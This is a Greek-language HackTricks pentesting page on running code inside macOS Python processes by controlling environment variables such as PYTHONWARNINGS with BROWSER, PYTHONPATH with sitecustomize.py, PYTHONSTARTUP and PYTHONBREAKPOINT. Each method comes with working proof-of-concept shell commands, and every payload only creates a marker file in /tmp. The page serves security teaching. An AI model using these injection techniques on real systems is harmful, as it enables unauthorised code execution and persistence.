# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Έγχυση εφαρμογής Python σε macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Μέσω των μεταβλητών περιβάλλοντος `PYTHONWARNINGS` και `BROWSER`

Αν ένας εισβολέας μπορεί να ελέγξει το περιβάλλον μιας διεργασίας Python, ο συνδυασμός των `PYTHONWARNINGS` και `BROWSER` μπορεί να προκαλέσει εκτέλεση εντολών όταν η Python εισάγει τη μονάδα `antigravity` κατά την επεξεργασία μιας ειδικά διαμορφωμένης επιλογής προειδοποίησης. Η τεχνική βασίζεται στο ότι η `antigravity` ανοίγει μια διεύθυνση URL με τη μονάδα `webbrowser` της Python, η οποία λαμβάνει υπόψη τη μεταβλητή περιβάλλοντος `BROWSER`.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Μέσω των `PYTHONPATH` και `sitecustomize.py`

Κατά την κανονική εκκίνηση, η μονάδα `site` της Python προσθέτει διαδρομές ειδικές για τον ιστότοπο και έπειτα επιχειρεί να εισαγάγει μια μονάδα με το όνομα `sitecustomize`. Τοποθετώντας έναν κατάλογο αναγνώσιμο από τον εισβολέα στην αρχή του `PYTHONPATH`, ένας εισβολέας που ελέγχει το περιβάλλον της διεργασίας μπορεί να κάνει την Python να εισαγάγει ένα ωφέλιμο φορτίο πριν από το σενάριο-στόχο. Η σημαία `-S` απενεργοποιεί την αυτόματη αρχικοποίηση του `site`, ενώ η απομονωμένη λειτουργία (`-I`) αγνοεί το `PYTHONPATH` και συνεπάγεται τις επιλογές `-s` και `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Για διατήρηση πρόσβασης μέσω εγγράψιμου ιστότοπου χρήστη αντί για κληρονομημένο `PYTHONPATH`, δείτε τα [αρχεία εκκίνησης Python `.pth`, `.start` και `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Μέσω των `PYTHONINSPECT` και `PYTHONSTARTUP` μετά από ένα σενάριο

Στην CPython 3.13 και νεότερες εκδόσεις, ένα σενάριο που εκκινείται με `PYTHONINSPECT=1` ξεκινά μια διαδραστική συνεδρία όταν ολοκληρωθεί. Αν η τυπική είσοδος είναι τερματικό και το PyREPL είναι διαθέσιμο, αυτή η συνεδρία εκτελεί το αρχείο που ορίζεται από το `PYTHONSTARTUP` **μετά** το σενάριο-στόχο και πριν από την προτροπή. Έτσι, ένας εισβολέας που ελέγχει τόσο τις κληρονομημένες μεταβλητές όσο και ένα αναγνώσιμο αρχείο εκκίνησης μπορεί να εκτελέσει κώδικα στη διεργασία-στόχο χωρίς να τροποποιήσει το σενάριό της. Αυτός είναι ένας μηχανισμός ενεργοποίησης μετά την εκτέλεση του σεναρίου, όχι ένα κανονικό άγκιστρο εκκίνησης.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Η αλυσίδα δεν εκτελεί το αρχείο εκκίνησης σε παλαιότερες εκδόσεις της CPython, όταν η τυπική είσοδος δεν είναι τερματικό ή όταν το `PYTHON_BASIC_REPL` επιβάλλει τη βασική REPL. Τα `-E` και `-I` αγνοούν τις μεταβλητές `PYTHON*`. Ελέγξτε τον πραγματικό διερμηνευτή και το περιβάλλον τερματικού προτού βασιστείτε σε αυτήν τη μέθοδο.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>Μέσω του `PYTHONBREAKPOINT`

Από την Python 3.7 (PEP 553), η ενσωματωμένη συνάρτηση `breakpoint()` εισάγει και καλεί ό,τι δείχνει το `sys.breakpointhook`, και ο στόχος αυτός καθορίζεται από τη μεταβλητή περιβάλλοντος **`PYTHONBREAKPOINT`** (`package.module.callable`). Τόσο η εισαγωγή της καθορισμένης μονάδας όσο και η κλήση της συνάρτησης εκτελούνται πριν εμφανιστεί κανονικά το πρόγραμμα εντοπισμού σφαλμάτων, οπότε ένας εισβολέας που ελέγχει το περιβάλλον μιας διεργασίας η οποία φτάνει σε μια κλήση `breakpoint()` (συνηθισμένο σε σενάρια συντήρησης/εντοπισμού σφαλμάτων, και μερικές φορές παραμένει σε διαδρομές παραγωγής) αποκτά τη δυνατότητα εκτέλεσης κώδικα.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

Σε αντίθεση με τα `PYTHONWARNINGS`/`PYTHONPATH`, εδώ απαιτείται ο στόχος να φτάσει πράγματι σε μια κλήση `breakpoint()`, αλλά η μέθοδος λειτουργεί επίσης αποκλειστικά μέσω των **παρενεργειών της εισαγωγής** της καθορισμένης μονάδας (ορίστε οποιαδήποτε μονάδα που μπορεί να εισαχθεί — για παράδειγμα, μια μονάδα τοποθετημένη πρώτη στο `PYTHONPATH` — της οποίας το ανώτατο επίπεδο εκτελεί κώδικα). Η ρύθμιση του `PYTHONBREAKPOINT=0` απενεργοποιεί εντελώς το άγκιστρο.



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Παραβίαση ασφάλειας μέσω μεταβλητών περιβάλλοντος - elttam](https://www.elttam.com/blog/env/)
- [2] [site — άγκιστρο ρύθμισης ειδικό για τον ιστότοπο](https://docs.python.org/3/library/site.html)
- [3] [Γραμμή εντολών και περιβάλλον Python](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — Ενσωματωμένα breakpoint() και PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [Αποστολή REPL του διερμηνευτή CPython (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [Εκτέλεση αρχείου εκκίνησης PyREPL του CPython (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
